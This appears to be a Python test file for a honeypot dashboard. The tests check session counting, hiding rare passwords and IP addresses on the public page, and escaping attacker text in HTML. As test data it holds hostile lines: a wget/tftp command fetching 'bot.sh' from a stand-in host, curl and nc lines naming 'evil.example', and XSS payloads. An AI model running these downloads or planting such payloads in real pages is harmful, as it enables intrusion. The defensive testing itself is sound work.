"""The dashboard shows text written by attackers, and its public page must not give away anybody's data."""

import json
import re
import time
from datetime import datetime, timedelta, timezone

import pytest

import dashboard
from log_stats import collect, mask

START = datetime(2026, 12, 14, 17, 42, tzinfo=timezone.utc)


def visit(ip: str, *events: dict, at: datetime = START) -> list[dict]:
    """One session as it stands in the log."""
    return [{"ts": at.isoformat(), "event": "connect", "src_ip": ip, "src_port": 1}, *events]


def login(password: str, username: str = "root", accepted: bool | None = None) -> dict:
    """Logs written before 2026-12-15 have no "accepted": then every login got in."""
    known = {} if accepted is None else {"accepted": accepted}
    return {"event": "login", "username": username, "password": password, **known}


def command(line: str) -> dict:
    return {"event": "command", "input": line}


def sessions(*visits: list[dict]) -> dict[str, list[dict]]:
    return {f"s{number}": events for number, events in enumerate(visits)}


def rows(stats, table: str) -> list[tuple]:
    return [(row.text, row.times, row.sources) for row in stats.tables[table].rows]


# ---------- counting ----------
def test_counts_how_far_every_visitor_got():
    stats = collect(sessions(
        visit("203.0.113.1"),
        visit("203.0.113.1", login("a")),
        visit("203.0.113.2", login("a"), command("id"), command("uname")),
        visit("203.0.113.3", login("b"), command("wget x"), {"event": "download", "command": "wget", "url": "http://x/"}),
        visit("203.0.113.4", login("c", accepted=False), login("d", accepted=False)),
        visit("203.0.113.4", login("e", accepted=False), login("f", accepted=True)),
    ))
    assert (stats.connections, stats.sources) == (6, 4)
    assert (stats.logged_in, stats.got_in, stats.ran_commands, stats.wanted_files) == (5, 4, 2, 1)
    assert rows(stats, "passwords") == [("a", 2, 2), *((password, 1, 1) for password in "bcdef")]


def test_our_own_visits_are_left_out():
    stats = collect(sessions(visit("198.51.100.1", login("hunter2")), visit("203.0.113.1", login("root"))),
                    own_addresses={"198.51.100.1"})
    assert stats.connections == 1
    assert rows(stats, "passwords") == [("root", 1, 1)]


def test_session_without_a_connect_event_is_not_counted():
    assert collect({"unknown": [login("a")]}).connections == 0


def test_timeline_has_no_holes_and_changes_to_days_on_a_long_run():
    short = collect(sessions(visit("203.0.113.1"), visit("203.0.113.2", at=START + timedelta(hours=3))))
    assert [count for _, count in short.timeline] == [1, 0, 0, 1]
    assert short.timeline[0][0] == START.replace(minute=0)

    long = collect(sessions(visit("203.0.113.1"), visit("203.0.113.2", at=START + timedelta(days=9))))
    assert [count for _, count in long.timeline] == [1, 0, 0, 0, 0, 0, 0, 0, 0, 1]


def test_commands_the_honeypot_could_not_answer_are_listed_for_us_only():
    log = sessions(*(visit(f"203.0.113.{n}", {"event": "output", "unknown": ["busybox2"]}) for n in range(5)))
    assert rows(collect(log), "unknown") == [("busybox2", 5, 5)]
    assert "unknown" not in collect(log, public=True).tables


# ---------- the public page ----------
def test_public_page_shows_only_what_several_addresses_sent():
    """123456 is in every bot's list. A password from one address may be somebody's real one."""
    log = sessions(visit("203.0.113.1", login("123456")), visit("203.0.113.2", login("123456")),
                   visit("203.0.113.3", login("123456"), login("My-Real-Passw0rd")),
                   visit("203.0.113.4", *[login("same-person")] * 50))
    stats = collect(log, public=True)
    assert rows(stats, "passwords") == [("123456", 3, 3)]
    assert stats.tables["passwords"].hidden == 2


def test_public_page_has_no_addresses():
    line = "cd /tmp; wget http://198.51.100.7:8080/bot.sh; tftp -g 198.51.100.8; ping6 2001:db8::7"
    link = {"event": "download", "command": "wget", "url": "http://evil.example/bot.sh"}
    page = dashboard.render(collect(sessions(*(visit(f"203.0.113.{n}", command(line), link) for n in range(1, 5))),
                                    public=True), public=True)
    assert "bot.sh" in page
    for secret in ("203.0.113", "198.51.100", "2001:db8", "evil.example"):
        assert secret not in page


@pytest.mark.parametrize(("raw", "masked"), [
    ("wget http://1.2.3.4/a", "wget http://[host]/a"),
    ("curl HTTPS://user:pw@evil.example:81/a?b", "curl HTTPS://[host]/a?b"),
    ("ftpget -u x 10.0.0.1 a", "ftpget -u x [address] a"),
    ("nc fe80::1 22", "nc [address] 22"),
    ("uname -a", "uname -a"),
])
def test_mask(raw, masked):
    assert mask(raw) == masked


@pytest.mark.parametrize("line", ["http://" * 6000, "1." * 20000, "a:" * 20000, "1" * 40000, ":" * 40000])
def test_mask_is_fast_on_hostile_lines(line):
    started = time.perf_counter()
    mask(line)
    assert time.perf_counter() - started < 1


# ---------- the HTML ----------
@pytest.mark.parametrize("public", [False, True])
def test_attacker_cannot_put_code_into_the_page(public):
    attack = "<script>alert(1)</script><img src=x onerror=alert(1)>\" onmouseover=\"x‮gpj.exe\x1b[2J"
    link = {"event": "download", "command": "wget", "url": f"http://x/{attack}"}
    log = sessions(*(visit(f"203.0.113.{n}", {"event": "client", "version": attack}, login(attack, attack),
                           command(attack), link, {"event": "output", "unknown": [attack]}) for n in range(4)))
    page = dashboard.render(collect(log, public=public), public=public)
    assert "&lt;script&gt;" in page
    assert "<script" not in page and "<img" not in page
    assert '" onmouseover="' not in page
    assert "‮" not in page and "\x1b" not in page
    assert "default-src 'none'" in page  # the browser would refuse a script even if one got in


def test_long_command_is_cut_in_the_page():
    page = dashboard.render(collect(sessions(visit("203.0.113.1", command("A" * 100_000)))), public=False)
    assert len(page) < 30_000
    assert "100,000 characters" in page


def test_page_without_visitors_is_still_a_page():
    page = dashboard.render(collect({}), public=False)
    assert "Nobody has come yet" in page


def test_main_writes_both_pages(tmp_path, monkeypatch):
    (tmp_path / "logs").mkdir()
    events = [{"session": "a", **event} for event in visit("203.0.113.1", login("only-once"))]
    events += [{"session": "b", **event} for event in visit("198.51.100.1", login("hunter2"))]
    (tmp_path / "logs" / "2026-12-14.jsonl").write_text("".join(json.dumps(event) + "\n" for event in events))
    (tmp_path / "own_addresses.txt").write_text("198.51.100.1\n")
    dashboard.main(tmp_path)

    private_file = tmp_path / "dashboard-private.html"
    private, public = private_file.read_text(), (tmp_path / "dashboard-public.html").read_text()
    assert "only-once" in private and "203.0.113.1" in private and "hunter2" not in private
    assert "only-once" not in public and "203.0.113.1" not in public
    assert re.search(r"do not publish", private, re.I) and not re.search(r"do not publish", public, re.I)
    assert private_file.stat().st_mode & 0o077 == 0
